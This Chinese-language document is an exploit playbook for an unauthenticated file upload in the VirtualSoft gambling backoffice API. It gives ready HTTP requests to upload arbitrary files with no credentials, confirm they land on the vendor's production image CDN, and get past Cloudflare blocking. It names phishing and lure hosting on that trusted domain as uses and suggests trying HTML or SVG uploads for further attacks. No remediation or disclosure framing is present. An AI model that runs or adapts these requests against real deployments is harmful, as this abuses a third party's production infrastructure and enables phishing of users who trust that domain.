# VirtualSoft Backoffice /Image/uploadImage 未鉴权任意文件上传

## 0. 适用面 / 前提
- 目标是 VirtualSoft 白标博彩后台体系：管理前端为 Webix SPA（admin.<brand>.com/codebase-<ver>/myapp.js），
  后端 API 在 backofficeapi.<brand>.com，会话头为 x-token / SessionName。
- 上传控件定义（前端原样）：
  `{ view:'my_uploader', name:'upload', upload: geturlApi() + 'Image/uploadImage' }`
  → multipart 字段名必须是 `upload`。
- 无需任何凭据：既不需要 x-token，也不需要 Cookie；服务端只下发匿名 SessionName cookie，从不用它做校验。

## 1. 未鉴权基线（先做，判断鉴权中间件在不在）
```
GET /Image/uploadImage HTTP/2
Host: backofficeapi.<brand>.com
User-Agent: <browser UA>
（不带 Cookie，不带 x-token）
```
实测回显：
```
HTTP/2 200
content-type: application/json
content-length: 0
```
关键点：是 **200 + 空体**。若回 `{"CodeError":20000,...}` 这类会话失效封套，说明该部署把 auth 中间件挂上了，
后续上传多半也会被拦 —— 这不是本漏洞的形态。

## 2. 无凭据上传
```
POST /Image/uploadImage HTTP/2
Host: backofficeapi.<brand>.com
User-Agent: <browser UA>
Content-Type: multipart/form-data; boundary=----artex

------artex
Content-Disposition: form-data; name="upload"; filename="probe.png"
Content-Type: image/png

<85B 1x1 PNG 字节 + 尾部自证标记 ARTEX-PROBE>
------artex--
```
实测回显（HTTP/2 200，content-length 172）：
```json
{"HasError":false,
 "url":"https://images.virtualsoft.tech/m/<token>.png",
 "success":"success",
 "AlertType":"Error",
 "AlertMessage":"2"}
```
说明：
- `HasError:false` + 有 `url` = 已落盘。
- `AlertType:"Error" / AlertMessage:"2"` 是平台模板告警字段的残留，与上传结果无关，不要据此判失败。
- `url` 落在 **images.virtualsoft.tech**，与被调 API 不同源；这是 VirtualSoft 平台的生产公共图片 CDN（GCS 后端）。

## 3. 匿名回读 + 完整性校验
```
GET https://images.virtualsoft.tech/m/<token>.png HTTP/2
User-Agent: <browser UA>
（不同请求、无任何凭据）
```
实测回显头：
```
HTTP/2 200
content-type: image/png
content-length: 85
server: UploadServer
cache-control: public, max-age=604800
x-goog-generation: 1794489596797156
x-goog-stored-content-length: 85
x-goog-hash: md5=2Nk483X2s2Vr8E/9mxu9YQ==
```
判定：`sha256sum` 本地文件与下载文件完全一致，尾部 `ARTEX7902-PROBE` 标记原样保留
（本例两侧均为 d0adda9cd01b0469813e572ab2fa7b52d129ec7a9eded5bc17a231620ba509ff）。

## 4. 影响与延伸
- 任意第三方可向 VirtualSoft 的**受信任生产图片域**投放任意内容，且 `Cache-Control` 7 天，
  适合做可信域托管的诱导素材 / 钓鱼图 / 以图床为跳板的第三方内容分发。
- 同一入口若未按扩展名改写 content-type，可尝试 `.html` / `.svg` 在 CDN 域下做内容型攻击面；
  投放前先看回读响应的 `content-type` 是否被服务端强制改写。

## 5. 排错清单
| 现象 | 原因 |
|---|---|
| `HasError:true` 且无 url | multipart 字段名不是 `upload`（写成 file/image/uploadFile 都取不到） |
| 403 / error code: 1009 | 前置 Cloudflare 按客户端指纹拦；补浏览器 UA + `Referer: https://admin.<brand>.com/` |
| 回显域名不是 images.virtualsoft.tech | 品牌侧自建了独立图片域，以返回值里的 url 为准确认 |
| 基线返回 CodeError 20000 | 该实例 auth 中间件已生效，本路径不适用 |